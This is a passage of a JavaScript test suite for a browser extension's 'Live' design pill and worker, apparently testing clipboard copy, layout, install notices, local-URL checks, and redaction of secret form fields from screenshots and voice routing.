    await pillPage.keyboard.press('Enter');
    assert.deepEqual((await ui()).versions, []);
    assert.deepEqual(await pageState(), before);
    await drawWith('polish');
    await versionsShown(5);
    await pill(() => ImpeccableLive.pill.root().activeElement?.blur());
    // The page can't keep a version for the person: a made-up Enter does nothing.
    await pill(() => document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true })));
    assert.equal((await ui()).versions.length, 5);
    assert.equal(await pill(() => window.copied), undefined);
    // Without the async clipboard (plain http off this machine) nothing is copied, and the versions stay.
    await pill(() => { window.clipboard = navigator.clipboard; Object.defineProperty(navigator, 'clipboard', { configurable: true, value: undefined }); });
    await pillPage.keyboard.press('Enter');
    await waitFor(`ImpeccableLive.pill.root().querySelector('.pa').textContent.includes('Copy works on localhost or https.')`);
    assert.equal((await ui()).versions.length, 5);
    await pill(() => Object.defineProperty(navigator, 'clipboard', { configurable: true, value: window.clipboard }));
    await pillPage.keyboard.press('Enter');
    await waitFor(`ImpeccableLive.pill.root().querySelector('.pa').textContent.includes('Copied for your coding agent')`);
    assert.deepEqual(await pageState(), before);
    const copied = await pill(() => window.copied);
    assert.match(copied, /^Page: \/pill\nElement: #hero \(Hero\)\nAction: polish\n\nHTML:\n<section class="hero v-root"><h1>Books closed by lunch\.<\/h1><\/section>\n\nCSS:\n\.v-root h1 \{ font-size: 64px; \}\n\nApply this design to the source of this element\.$/);
  });

  it('keeps the bar inside the window: wrapped in a narrow one, and held on screen when its element scrolls away', async () => {
    const hero = await (await pillPage.$('#hero')).boundingBox();
    await pillPage.mouse.move(hero.x + hero.width - 10, hero.y + hero.height - 10);
    await pillPage.mouse.click(hero.x + hero.width - 10, hero.y + hero.height - 10);
    await drawWith('polish');
    await versionsShown(5);
    const frames = () => pill(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
    try {
      await pillPage.setViewport({ width: 390, height: 700 });
      await frames();
      // Quick theme toggle flips light/dark on the bar, and both bars stay inside a 390px viewport.
      await press('.gbar [data-a="theme"]');
      const firstTheme = await pill(() => ImpeccableLive.pill.root().querySelector('.ui').getAttribute('data-bar-theme'));
      assert.ok(firstTheme === 'light' || firstTheme === 'dark', `theme toggle set ${firstTheme}`);
      await press('.gbar [data-a="theme"]');
      const secondTheme = await pill(() => ImpeccableLive.pill.root().querySelector('.ui').getAttribute('data-bar-theme'));
      assert.equal(secondTheme, firstTheme === 'dark' ? 'light' : 'dark');
      const gbarRect = await pill(() => { const r = ImpeccableLive.pill.root().querySelector('.gbar').getBoundingClientRect(); return { left: r.left, right: r.right, width: innerWidth }; });
      assert.ok(gbarRect.left >= 0 && gbarRect.right <= gbarRect.width, `gbar sits at ${gbarRect.left}..${gbarRect.right} in ${gbarRect.width}`);
      await pillPage.setViewport({ width: 320, height: 700 });
      await frames();
      const outside = await pill(() => [...ImpeccableLive.pill.root().querySelectorAll('.pa button')]
        .map((b) => [b.dataset.a ?? b.dataset.v, b.getBoundingClientRect()]).filter(([, r]) => r.left < 0 || r.right > innerWidth).map(([name]) => name));
      assert.deepEqual(outside, []);
      await pill(() => { document.body.style.height = '4000px'; scrollTo(0, 3000); });
      await frames();
      const bar = await pill(() => {
        const r = ImpeccableLive.pill.root().querySelector('.pa').getBoundingClientRect();
        const g = ImpeccableLive.pill.root().querySelector('.gbar').getBoundingClientRect();
        return { top: r.top, bottom: r.bottom, gbarTop: g.top, height: innerHeight };
      });
      assert.ok(bar.top >= 0 && bar.bottom <= bar.gbarTop, `the bar sits at ${bar.top}..${bar.bottom} above gbar at ${bar.gbarTop} in a window ${bar.height} high`);
    } finally {
      await pill(() => { scrollTo(0, 0); document.body.style.height = ''; });
      await pillPage.setViewport({ width: 1024, height: 700 });
      await pillPage.keyboard.press('Escape');
    }
  });

  it('says what’s missing as a notice that never picks, leaves the page its keys, and gives way to Live', async () => {
    const page = await browser.newPage();
    try {
      await page.setViewport({ width: 390, height: 700 });
      await page.setRequestInterception(true);
      page.on('request', (r) => (new URL(r.url()).hostname === 'app.test' ? r.respond({ status: 200, contentType: 'text/html', body: PILL_PAGE }) : r.abort()));
      await page.goto('http://app.test/notice');
      await page.evaluate(() => {
        Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async (text) => { window.copied = text; } } });
        // As the worker puts it there for a notice (live/worker.js `notice`): quiet, so it doesn't start picking.
        window.ImpeccableLive = { quiet: true, connect: () => ({ onMessage: { addListener() {} }, onDisconnect: { addListener() {} }, disconnect() {}, postMessage: (m) => (window.sent ??= []).push(m) }) };
      });
      await page.addScriptTag({ content: LIVE + '\n' + source('account/live/pill.js') });
      const text = () => page.evaluate(() => { const root = ImpeccableLive.pill.root(); const pa = root?.host.isConnected ? root.querySelector('.pa') : null; return pa && !pa.hidden ? [...pa.querySelectorAll('.txt, code, button')].map((n) => n.textContent.trim()).filter(Boolean).join(' ') : ''; });
      const press = async (sel) => (await page.evaluateHandle((s) => ImpeccableLive.pill.root().querySelector(s), sel)).asElement().click();
      assert.equal(await page.evaluate(() => ImpeccableLive.pill.root()), null, 'put there, and nothing drawn until a notice');
      await page.evaluate(() => ImpeccableLive.pill.notice({ loop: 'absent' }));
      assert.equal(await text(), 'Live needs Impeccable Loop. npx impeccable loop install Copy');
      assert.deepEqual(await page.evaluate(() => { const r = ImpeccableLive.pill.root().querySelector('.pa').getBoundingClientRect(); return [r.left >= 0, r.right <= innerWidth, r.bottom <= innerHeight]; }), [true, true, true], 'inside a 390 window');
      // The page keeps its Escape, and the pointer outlines nothing.
      await page.evaluate(() => { window.esc = 0; addEventListener('keydown', (e) => { if (e.key === 'Escape') window.esc++; }); });
      await page.keyboard.press('Escape');
      const cta = await (await page.$('#cta')).boundingBox();
      await page.mouse.move(cta.x + 5, cta.y + 5);
      await page.mouse.move(cta.x + 8, cta.y + 8);
      assert.deepEqual(await page.evaluate(() => [window.esc, ImpeccableLive.pill.root().querySelector('.tag').hidden]), [1, true]);
      await press('[data-a="copy"]');
      await page.waitForFunction(() => ImpeccableLive.pill.root().querySelector('[data-a="copy"]').textContent === 'Copied');
      assert.equal(await page.evaluate(() => window.copied), 'npx impeccable loop install');
      await page.evaluate(() => { window.clipboard = navigator.clipboard; Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText: async () => { throw new Error('denied'); } } }); });
      await page.evaluate(() => ImpeccableLive.pill.notice({ loop: 'update' }));
      await press('[data-a="copy"]');
      await page.waitForFunction(() => ImpeccableLive.pill.root().querySelector('[data-a="copy"]').textContent === 'Couldn’t copy');
      await page.evaluate(() => Object.defineProperty(navigator, 'clipboard', { configurable: true, value: window.clipboard }));
      await page.evaluate(() => ImpeccableLive.pill.notice({ designer: 'none', origin: 'http://app.test' }));
      assert.equal(await text(), 'No designer for this app yet. In its repo, ask your coding agent to run: npx impeccable designer Copy', 'a new notice starts with its own Copy');
      await page.evaluate(() => ImpeccableLive.pill.notice({ loop: 'absent', found: 'staging' }));
      assert.equal(await text(), 'Your Loop is for staging. Switch this extension to staging in Settings to use Live. Open Settings');
      await press('[data-a="settings"]');
      await press('[data-a="close"]');
      assert.deepEqual([await page.evaluate(() => window.sent), await text()], [[{ notice: 'settings' }, { notice: 'closed', key: 'found' }], '']);
      // Live starting takes its place, and no notice covers Live in use.
      await page.evaluate(() => { ImpeccableLive.pill.notice({ loop: 'closed' }); ImpeccableLive.pill.start(); ImpeccableLive.pill.notice({ loop: 'update' }); });
      assert.equal(await text(), '');
    } finally {
      await page.close();
    }
  });

  it('starts only on a local app', () => {
    const local = ['http://localhost:5173/', 'https://127.0.0.1:3000/x', 'http://[::1]:8080/', 'http://shop.localhost/', 'http://mac.local/',
      'http://fernbook.test/', 'http://10.0.0.4/', 'http://172.20.1.1/', 'http://192.168.1.20:3000/'];
    const remote = ['https://example.com/', 'http://172.32.0.1/', 'http://8.8.8.8/', 'file:///Users/x/index.html', 'http://app.localhost/app/x', 'chrome://newtab/'];
    assert.deepEqual([local.filter(isLocalApp), remote.filter(isLocalApp)], [local, []]);
  });

  it('is left out of the align and scan captures', async () => {
    const excluded = await pill(async (script) => {
      let listener;
      const seen = [];
      window.__impeccableSnapshot = {
        capture(options) { seen.push([options?.exclude?.(document.querySelector('.impeccable-live')) ?? false, options?.exclude?.(document.getElementById('hero')) ?? false]); return { error: 'stop' }; },
      };
      window.__impeccableCreateOverlay = () => ({ clearOverlays() {} });
      Object.defineProperty(window, 'chrome', { configurable: true, value: { runtime: { onMessage: { addListener(fn) { listener = fn; } }, sendMessage: async () => ({}) } } });
      (0, eval)(script);
      await new Promise((resolve) => listener({ action: 'measure', instrument: 'align' }, {}, resolve));
      await new Promise((resolve) => listener({ action: 'scan', scanId: 's1' }, {}, resolve));
      for (let i = 0; i < 50 && seen.length < 2; i++) await new Promise((resolve) => setTimeout(resolve, 10));
      return seen;
    }, source('content/content-script.js'));
    assert.deepEqual(excluded, [[true, false], [true, false]]);
  });

  it('drops collapsed, hidden, overflowing and no-op variants at 0ms, honors visual drop replies, and excludes secret fields from voice routing', async () => {
    const res = await pill(async () => {
      const { render } = globalThis.ImpeccableLive;
      const geomResults = {
        healthy: render.checkGeometry({ width: 320, height: 180, clientWidth: 320, scrollWidth: 320 }),
        collapsed: render.checkGeometry({ width: 0, height: 180, clientWidth: 0, scrollWidth: 0 }),
        hidden: render.checkGeometry({ width: 320, height: 180, clientWidth: 320, scrollWidth: 320, hidden: true }),
        overflow: render.checkGeometry({ width: 320, height: 180, clientWidth: 320, scrollWidth: 420 }),
        scrollableOk: render.checkGeometry({ width: 320, height: 180, clientWidth: 320, scrollWidth: 640, scrollableX: true }),
        baselineOk: render.checkGeometry({ width: 320, height: 180, clientWidth: 320, scrollWidth: 420, originalOverflowX: 100 }),
        noOp: render.checkGeometry({ width: 320, height: 180, clientWidth: 320, scrollWidth: 320, matchedEdits: 0, hasCssChange: false }),
      };

      // Add secret fields (password, card without autocomplete, short numeric OTP), hidden/secret-marked text, placeholder, and a textarea so collectVoiceElements proves full redaction.
      document.body.insertAdjacentHTML(
        'beforeend',
        '<section id="auth-box" style="margin:20px">'
        + '<input id="f-pwd" type="password" aria-label="Master password" value="hunter2" style="width:120px;height:24px">'
        + '<input id="f-card" type="text" name="cardNumber" autocomplete="off" style="width:120px;height:24px">'
        + '<input id="f-num" type="text" inputmode="numeric" style="width:80px;height:24px">'
        + '<input id="f-tok" type="text" name="token" autocomplete="off" style="width:80px;height:24px">'
        + '<input id="f-camel" type="text" name="otpCode" autocomplete="off" style="width:80px;height:24px">'
        + '<input id="f-acro-otp" type="text" name="OTPCode" autocomplete="off" style="width:80px;height:24px">'
        + '<input id="f-acro-pin" type="text" name="PINCode" autocomplete="off" style="width:80px;height:24px">'
        + '<input id="f-pin" type="text" name="pin_code" autocomplete="off" style="width:80px;height:24px">'
        + '<input id="f-ssn" type="text" name="social_security_number" autocomplete="off" style="width:80px;height:24px">'
        + '<button id="public-cta" style="width:120px;height:32px">Upgrade now<span style="display:none">HIDDEN_TOKEN</span></button>'
        + '<div style="opacity:0"><button id="ghost-btn" style="width:120px;height:32px">GHOST_ANCESTOR</button></div>'
        + '</section>'
        + '<section id="notes-box" style="margin:20px">'
        + '<h2>Summary<span style="display:none">SECRET_HIDDEN</span></h2>'
        + '<div style="display:none"><label for="draft-area">HIDDEN_ANCESTOR_LABEL</label></div>'
        + '<label for="draft-area">Notes<span style="display:none">LABEL_HIDDEN</span></label>'
        + '<textarea id="draft-area" placeholder="PLACEHOLDER_LEAK" style="width:160px;height:40px">Private draft</textarea>'
        + '<button id="other-cta" style="width:120px;height:32px">Keep browsing</button>'
        + '</section>',
      );
      const { elements } = ImpeccableLive.pill.collectVoiceElements();
      const allLabels = elements.map((e) => e.label).join(' | ');
      const hasSecretEl = elements.some((e) => e.label.includes('Master password') || e.role === 'input');
      const hasLeakedText = ['Private draft', 'HIDDEN_TOKEN', 'SECRET_HIDDEN', 'LABEL_HIDDEN', 'PLACEHOLDER_LEAK', 'GHOST_ANCESTOR', 'HIDDEN_ANCESTOR_LABEL'].some((s) => allLabels.includes(s));
      const ctaEntry = elements.find((e) => e.label === 'Upgrade now');
      const otherEntry = elements.find((e) => e.label === 'Keep browsing');

      // Test routeVoice selects the matched non-secret element, drops stale answers after user moves on, and settles on port disconnect.
      const voiceRequests = [];
      let voiceListener = null;
      let disconnectListener = null;
      let releaseStale = null;
      ImpeccableLive.connect = () => ({
        onMessage: { addListener(fn) { voiceListener = fn; } },
        onDisconnect: { addListener(fn) { disconnectListener = fn; } },
        postMessage(m) {
          if (m.voiceElement) {
            voiceRequests.push(m.voiceElement);
            if (voiceRequests.length === 1) {
              setTimeout(() => voiceListener({ voiceElement: { id: m.voiceElement.id, ref: ctaEntry.ref, confidence: 0.96 } }), 0);
            } else if (voiceRequests.length === 2) {
              releaseStale = () => voiceListener({ voiceElement: { id: m.voiceElement.id, ref: otherEntry.ref, confidence: 0.9 } });
            } else {
              setTimeout(() => disconnectListener?.(), 0);
            }
          } else if (m.snap) {
            setTimeout(() => voiceListener({ snap: null, snapId: m.snap?.id }), 0);
          }
        },
        disconnect() {},
      });
      ImpeccableLive.pill.close();
      ImpeccableLive.pill.start();
      const routed = await ImpeccableLive.pill.routeVoice('the upgrade button');
      const pickedId = routed.element?.id ?? null;
      // Start a second voice request, then change selection (close+start / new draw) before its answer arrives -> stale answer must be ignored.
      const stalePromise = ImpeccableLive.pill.routeVoice('keep browsing');
      ImpeccableLive.pill.routeVoice('dropped request');
      // Mutate pick state by starting a fresh pick via click-equivalent close/start won't keep waiter, so simulate pick change via S.el change:
      await new Promise((r) => setTimeout(r, 10));
      document.getElementById('other-cta').dispatchEvent(new MouseEvent('pointerdown', { bubbles: true }));
      const disconnected = await ImpeccableLive.pill.routeVoice('third request');
      releaseStale?.();
      const staleResult = await stalePromise;
      document.getElementById('auth-box')?.remove();
      document.getElementById('notes-box')?.remove();
      return { geomResults, hasSecretEl, hasLeakedText, ctaFound: Boolean(ctaEntry), voiceCount: voiceRequests.length, pickedId, disconnectedRef: disconnected.ref, staleRef: staleResult.ref };
    });
    assert.deepEqual(res.geomResults, {
      healthy: null,
      collapsed: 'collapsed',
      hidden: 'hidden',
      overflow: 'horizontal-overflow',
      scrollableOk: null,
      baselineOk: null,
      noOp: 'no-op',
    });
    assert.equal(res.hasSecretEl, false, 'password, cardNumber without autocomplete, and numeric OTP fields are omitted from voice elements');
    assert.equal(res.hasLeakedText, false, 'form values, hidden descendants, and placeholders are omitted from voice candidate labels');
    assert.equal(res.ctaFound, true);
    assert.equal(res.pickedId, 'public-cta');
    assert.equal(res.disconnectedRef, null, 'disconnected voice calls settle promptly to null');
    assert.equal(res.staleRef, null, 'stale voice answers after disconnect/selection change settle to null');
  });

  it('crops strictly to element pixel bounds, blocks shadow-DOM/no-autocomplete/mutated captures, checks later versions, and fails empty draws', async () => {
    const page = await browser.newPage();
    await page.setViewport({ width: 1024, height: 700 });
    await page.setRequestInterception(true);
    page.on('request', (r) => (r.url().startsWith('http://app.test/') ? r.respond({ status: 200, contentType: 'text/html', body: PAGE }) : r.abort()));
    try {
      await page.goto('http://app.test/');
      for (const file of ['sanitize', 'edits', 'capture', 'render', 'outbound', 'pill']) {
        await page.addScriptTag({ content: source(`account/live/${file}.js`) });
      }
      await page.evaluate(() => {
        window.__onMsg = null;
        window.__lastDrawId = null;
        window.__checks = [];
        window.__payloads = [];
        window.__holdSnap = null;
        // Build a full-viewport test bitmap: red outside the active element's rect, bright green inside it.
        window.__makeSnap = () => {
          const target = document.querySelector('[data-live-variant] > .v-root') ?? document.getElementById('hero');
          const r = target.getBoundingClientRect();
          const c = document.createElement('canvas');
          c.width = innerWidth; c.height = innerHeight;
          const ctx = c.getContext('2d');
          ctx.fillStyle = '#ff0000';
          ctx.fillRect(0, 0, c.width, c.height);
          ctx.fillStyle = '#00ff00';
          ctx.fillRect(r.left, r.top, r.width, r.height);
          return c.toDataURL('image/png');
        };
        ImpeccableLive.connect = () => ({
          onMessage: { addListener(fn) { window.__onMsg = fn; } },
          onDisconnect: { addListener() {} },
          postMessage(m) {
            if (m.snap) {
              const snapId = m.snap?.id;
              const reply = () => window.__onMsg({ snap: window.__makeSnap(), snapId });
              if (window.__holdSnap) window.__holdSnap(reply, snapId);
              else setTimeout(reply, 0);
            }
            if (m.draw) window.__lastDrawId = m.draw.id;
            if (m.checkVariant) {
              window.__checks.push(m.checkVariant.index);
              window.__payloads.push(m.checkVariant);
            }
          },
          disconnect() {},
        });
        ImpeccableLive.pill.close();
        ImpeccableLive.pill.start();
      });
      const hero = await (await page.$('#hero')).boundingBox();
      await page.mouse.move(hero.x + 10, hero.y + 10);
      await page.mouse.click(hero.x + 10, hero.y + 10);
      await page.keyboard.type('cleaner');
      await page.keyboard.press('Enter');
      await page.waitForFunction(() => window.__lastDrawId != null);
      const part1 = await page.evaluate(async () => {
        const waitChecks = async (ms = 120) => new Promise((r) => setTimeout(r, ms));
        const id = window.__lastDrawId;
        window.__onMsg({ draw: id, pick: 'p1', sight: true });
        // Variant 0: collapsed (display:none) -> dropped at 0ms before showing.
        window.__onMsg({ draw: id, variant: { index: 0, html: '<section class="v-root" style="display:none"></section>', css: '' } });
        // Variant 1: fade-in animation starting at opacity 0 -> kept, visually checked as V1.
        window.__onMsg({
          draw: id,
          variant: {
            index: 1,
            html: '<section class="v-root"><h1>First fade-in</h1></section>',
            css: '@keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } } .v-root { opacity: 0; animation: fadeIn 0.4s forwards; }',
          },
        });
        // Variant 2: healthy -> shown as V2 when switched or after V1 drops.
        window.__onMsg({ draw: id, variant: { index: 2, html: '<section class="v-root"><h1>Second good</h1></section>', css: '' } });
        const countBeforeDrop = ImpeccableLive.pill.root().querySelectorAll('.pa [data-v]:not([data-v="0"])').length;
        await waitChecks();
        const checkedFirst = [...window.__checks];

        // Verify the uploaded crop contains ONLY green element pixels (zero red pixels from outside the box).
        const verifyGreen = async (imgObj) => {
          const img = await new Promise((res, rej) => { const i = new Image(); i.onload = () => res(i); i.onerror = rej; i.src = `data:${imgObj.mediaType};base64,${imgObj.dataBase64}`; });
          const c = document.createElement('canvas'); c.width = img.naturalWidth; c.height = img.naturalHeight;
          const ctx = c.getContext('2d'); ctx.drawImage(img, 0, 0);
          const { data } = ctx.getImageData(0, 0, c.width, c.height);
          for (let i = 0; i < data.length; i += 4) if (data[i] > 80 || data[i + 1] < 160) return false;
          return true;
        };
        const firstPayload = window.__payloads[0];
        const cropOnlyElementPixels = Boolean(firstPayload?.variantImage && firstPayload?.originalImage
          && await verifyGreen(firstPayload.variantImage) && await verifyGreen(firstPayload.originalImage));

        // Visual check drops variant 1 -> variant 2 promotes and gets visually checked too.
        window.__onMsg({ variantCheck: { draw: id, index: 1, drop: true, reason: 'broken' } });
        const countAfterDrop = ImpeccableLive.pill.root().querySelectorAll('.pa [data-v]:not([data-v="0"])').length;
        const shownText = document.querySelector('[data-live-variant] h1')?.textContent ?? '';
        await waitChecks();
        const checkedAfterPromote = [...window.__checks];

        // Variant 3 arrives; a display:contents secret container whose child overlaps the box blocks upload, AND an open shadow-DOM card field blocks upload.
        const contentsSecret = document.createElement('div');
        contentsSecret.id = 'contents-secret-wrap';
        contentsSecret.setAttribute('data-impeccable-secret-field', '');
        contentsSecret.style.cssText = 'display:contents';
        contentsSecret.innerHTML = '<span style="position:fixed;left:20px;top:20px;width:120px;height:30px;z-index:9999">4111</span>';
        document.body.append(contentsSecret);
        window.__onMsg({ draw: id, variant: { index: 3, html: '<section class="v-root"><h1>Third overlapped</h1></section>', css: '' } });
        const v2Btn = ImpeccableLive.pill.root().querySelector('.pa [data-v="2"]').getBoundingClientRect();
        const v1Btn = ImpeccableLive.pill.root().querySelector('.pa [data-v="1"]').getBoundingClientRect();
        return {
          countBeforeDrop, countAfterDrop, shownText, checkedFirst, checkedAfterPromote, cropOnlyElementPixels,
          v2: { x: v2Btn.left + v2Btn.width / 2, y: v2Btn.top + v2Btn.height / 2 },
          v1: { x: v1Btn.left + v1Btn.width / 2, y: v1Btn.top + v1Btn.height / 2 },
        };
      });
      // Switch to variant 3 while display:contents secret container child overlaps -> no upload.
      await page.mouse.click(part1.v2.x, part1.v2.y);
      const checkedWithContentsSecret = await page.evaluate(async () => {
        await new Promise((r) => setTimeout(r, 120));
        document.getElementById('contents-secret-wrap')?.remove();
        // Now test open shadow-DOM card field (no autocomplete) overlapping the box.
        const shadowHost = document.createElement('div');
        shadowHost.id = 'shadow-secret-host';
        shadowHost.style.cssText = 'position:fixed;left:20px;top:20px;width:120px;height:30px;z-index:9999';
        const sr = shadowHost.attachShadow({ mode: 'open' });
        sr.innerHTML = '<input name="cardNumber" autocomplete="off" value="4111 1111" style="width:120px;height:30px">';
        document.body.append(shadowHost);
        return [...window.__checks];
      });
      await page.mouse.click(part1.v1.x, part1.v1.y);
      await page.mouse.click(part1.v2.x, part1.v2.y);
      const checkedWithShadowOverlap = await page.evaluate(async () => {
        await new Promise((r) => setTimeout(r, 120));
        document.getElementById('shadow-secret-host')?.remove();
        // Verify pinch-zoom (visualViewport.scale !== 1) also refuses visual upload.
        window.__origVV = Object.getOwnPropertyDescriptor(window, 'visualViewport');
        Object.defineProperty(window, 'visualViewport', { configurable: true, get: () => ({ scale: 2, offsetLeft: 10, offsetTop: 10 }) });
        return [...window.__checks];
      });
      await page.mouse.click(part1.v1.x, part1.v1.y);
      await page.mouse.click(part1.v2.x, part1.v2.y);
      const checkedWithPinchZoom = await page.evaluate(async () => {
        await new Promise((r) => setTimeout(r, 120));
        if (window.__origVV) Object.defineProperty(window, 'visualViewport', window.__origVV);
        else delete window.visualViewport;
        // Hold the next snap so we can inject a transient DOM overlay mid-capture AND send a mismatched stale snapId -> must drop.
        window.__releaseSnap = null;
        window.__holdSnap = (release, snapId) => {
          // Deliver a stale reply for an older snapId first: pill must ignore it.
          window.__onMsg({ snap: window.__makeSnap(), snapId: snapId - 1 });
          window.__releaseSnap = release;
        };
        return [...window.__checks];
      });
      await page.mouse.click(part1.v1.x, part1.v1.y);
      await page.mouse.click(part1.v2.x, part1.v2.y);
      await page.waitForFunction(() => typeof window.__releaseSnap === 'function');
      const checkedAfterTransientMutation = await page.evaluate(async () => {
        const flash = document.createElement('div');
        document.body.append(flash);
        flash.remove();
        window.__holdSnap = null;
        window.__releaseSnap();
        await new Promise((r) => setTimeout(r, 120));
        // Now hold again and switch versions mid-capture -> viewGen check must reject stale pixels.
        window.__releaseSnap = null;
        window.__holdSnap = (release) => { window.__releaseSnap = release; };
        return [...window.__checks];
      });
      await page.mouse.click(part1.v1.x, part1.v1.y);
      await page.mouse.click(part1.v2.x, part1.v2.y);
      await page.waitForFunction(() => typeof window.__releaseSnap === 'function');
      await page.mouse.click(part1.v1.x, part1.v1.y);
      const part2 = await page.evaluate(async () => {
        window.__holdSnap = null;
        window.__releaseSnap();
        await new Promise((r) => setTimeout(r, 120));
        const checkedAfterMidSwitch = [...window.__checks];
        const id = window.__lastDrawId;
        // Drop all remaining versions while streaming, then end stream -> must surface a failure message.
        window.__onMsg({ variantCheck: { draw: id, index: 2, drop: true, reason: 'broken' } });
        window.__onMsg({ variantCheck: { draw: id, index: 3, drop: true, reason: 'broken' } });
        window.__onMsg({ draw: id, done: true });
        const emptyFailureShown = Boolean(ImpeccableLive.pill.root().querySelector('.c-err'));
        return { checkedAfterMidSwitch, emptyFailureShown };
      });
      assert.deepEqual(
        {
          countBeforeDrop: part1.countBeforeDrop,
          countAfterDrop: part1.countAfterDrop,
          shownText: part1.shownText,
          cropOnlyElementPixels: part1.cropOnlyElementPixels,
          checkedFirst: part1.checkedFirst,
          checkedAfterPromote: part1.checkedAfterPromote,
          checkedWithContentsSecret,
          checkedWithShadowOverlap,
          checkedWithPinchZoom,
          checkedAfterTransientMutation,
          checkedAfterMidSwitch: part2.checkedAfterMidSwitch,
          emptyFailureShown: part2.emptyFailureShown,
        },
        {
          countBeforeDrop: 2,
          countAfterDrop: 1,
          shownText: 'Second good',
          cropOnlyElementPixels: true,
          checkedFirst: [1],
          checkedAfterPromote: [1, 2],
          checkedWithContentsSecret: [1, 2],
          checkedWithShadowOverlap: [1, 2],
          checkedWithPinchZoom: [1, 2],
          checkedAfterTransientMutation: [1, 2],
          checkedAfterMidSwitch: [1, 2],
          emptyFailureShown: true,
        },
      );
    } finally {
      await page.close();
    }
  });
});

// The worker's half (account/live/worker.js) on a stubbed Chrome: who it hears, and when it asks the server.
describe('Live worker', () => {
  const wait = () => new Promise((resolve) => setTimeout(resolve, 20));
  // Every storage call answers a little later, as Chrome's does, so writes that overlap really overlap.
  const later = (value) => new Promise((resolve) => setTimeout(() => resolve(value), 2));
  async function liveWorker({ local = {}, ack = { ok: true }, url = 'http://localhost:5173/', liveAnswer = null } = {}) {
    const heard = { connect: [], committed: [] };
    const scripts = [];
    const told = [];
    const opened = [];
    let signIns = 0;
    const kept = {};
    const requests = [];
    const account = { hold: null };
    const tabs = { active: true, captured: 0, url, ack, activated: new Set(), onCapture: null };
    globalThis.chrome = {
      runtime: { id: 'ext', onConnect: { addListener: (f) => heard.connect.push(f) }, getURL: (path) => `chrome-extension://ext/${path}` },
      webNavigation: { onCommitted: { addListener: (f) => heard.committed.push(f) }, async getFrame({ tabId }) { return { url: tabs.url, documentId: `doc-${tabId}` }; } },
      tabs: {
        onRemoved: { addListener() {} },
        onActivated: { addListener(fn) { tabs.activated.add(fn); }, removeListener(fn) { tabs.activated.delete(fn); } },
        async sendMessage(tabId, message, options) { told.push([tabId, options?.documentId, message.liveLoop]); return tabs.ack; },
        async create({ url }) { opened.push(url); },
        async get(id) { return { id, windowId: 1, active: tabs.active }; },
        async captureVisibleTab() { tabs.captured++; if (tabs.onCapture) await tabs.onCapture(); return 'data:image/png;base64,AAAA'; },
      },
      scripting: { async executeScript({ target, files, func }) { scripts.push(files ? 'files' : String(func).includes('quiet') ? 'quiet' : 'probe'); return [{ result: scripts.includes('files'), documentId: `doc-${target.tabId}` }]; } },
      storage: {
        session: {
          async get(key) { return later({ [key]: kept[key] }); },
          async set(values) { await later(); Object.assign(kept, values); },
          async remove(key) { await later(); delete kept[key]; },
        },
        local: {
          async get(key) { return later({ [key]: local[key] }); },
          async set(values) { await later(); Object.assign(local, values); },
          async remove(key) { await later(); delete local[key]; },
        },
      },
    };
    const { serveLive } = await import(`../extension/account/live/worker.js?${Math.random()}`);
    const served = serveLive({
      chosen: Promise.resolve(),
      signIn: async () => { signIns++; },
      session: {
        async signedIn() { if (account.hold) await account.hold; return true; },
        async me() { return { pro: true }; },
        async liveOffered() { return true; },
        async holds() { return true; },
        async asks() { return true; },
        async live(path, body, signal) {
          requests.push(path);
          if (liveAnswer) return liveAnswer(path, body, signal);
          return new Response('{"pick":"p1"}\n{"done":true}\n', { status: 200 });
        },
      },
    });
    const connect = (sender) => {
      const listeners = [];
      const posted = [];
      let closed = false;
      const port = { name: 'live', sender, onMessage: { addListener: (f) => listeners.push(f) }, onDisconnect: { addListener() {} }, postMessage: (m) => posted.push(m), disconnect() { closed = true; } };
      for (const f of heard.connect) f(port);
      return { send: (m) => { for (const f of listeners) f(m); }, posted, gone: () => closed };
    };
    const start = (tabId) => served.start(tabId);
    const navigate = (tabId) => { for (const f of heard.committed) f({ tabId, frameId: 0 }); };
    return { connect, start, navigate, requests, account, tabs, notice: served.notice, scripts, told, opened, local, signIns: () => signIns };
  }
  const pillIn = (tabId, documentId = `doc-${tabId}`) => ({ id: 'ext', tab: { id: tabId }, frameId: 0, documentId, url: 'http://localhost:5173/' });
  const draw = { draw: { id: 1, action: 'bolder', ask: '', pick: { label: 'Hero', url: 'http://localhost:5173/', html: '<section></section>', css: '' } } };

  it('hears a pill only from the document it was put into, and forgets it when the tab navigates', async () => {
    const w = await liveWorker();
    assert.equal(await w.start(7), 'doc-7');
    const pill = w.connect(pillIn(7));
    pill.send(draw);
    await wait();
    assert.deepEqual(w.requests, ['/live/variants']);
    assert.deepEqual(pill.posted.at(-1), { draw: 1, done: true });
    const other = w.connect(pillIn(7, 'doc-other'));
    other.send(draw);
    await wait();
    assert.deepEqual(other.posted, [{ draw: 1, failed: 'failed' }], 'another document in the same tab is not heard');
    w.navigate(7);
    await wait();
    pill.send(draw);
    await wait();
    assert.deepEqual(pill.posted.at(-1), { draw: 1, failed: 'failed' });
    assert.deepEqual(w.requests, ['/live/variants'], 'nothing is asked for after the tab navigated');
  });

  it('hears no extension page on the pill’s port: Live has no button in the side panel', async () => {
    const w = await liveWorker();
    assert.equal(w.connect({ id: 'ext', url: 'chrome-extension://ext/walks/panel/panel.html' }).gone(), true);
  });

  it('puts the pill in for a notice without starting it, says it again only where it wasn’t closed, and answers its presses', async () => {
    const w = await liveWorker();
    const front = { tabId: 7, docId: 'doc-7' };
    await w.notice(front, { loop: 'absent' });
    assert.deepEqual([w.scripts, w.told], [['probe', 'quiet', 'files'], [[7, 'doc-7', { notice: { loop: 'absent' } }]]]);
    const pill = w.connect(pillIn(7));
    pill.send({ notice: 'settings' });
    pill.send({ notice: 'sign-in' });
    pill.send({ notice: 'closed', key: 'absent' });
    await wait();
    assert.deepEqual([w.opened, w.signIns(), w.requests], [['chrome-extension://ext/popup/settings.html'], 1, []]);
    await w.notice(front, { loop: 'absent' });
    assert.equal(w.told.length, 1, 'closed on this app: not said again this session');
    await w.notice(front, { loop: 'closed' });
    assert.deepEqual([w.told.at(-1), w.scripts.length], [[7, 'doc-7', { notice: { loop: 'closed' } }], 4], 'another reason is, in the pill already there');
    await w.notice(front, null);
    await w.notice({ tabId: 7, docId: 'doc-gone' }, { loop: 'update' });
    assert.deepEqual(w.told.at(-1), [7, 'doc-7', { notice: null }], 'taken away; and a page loaded since gets nothing');
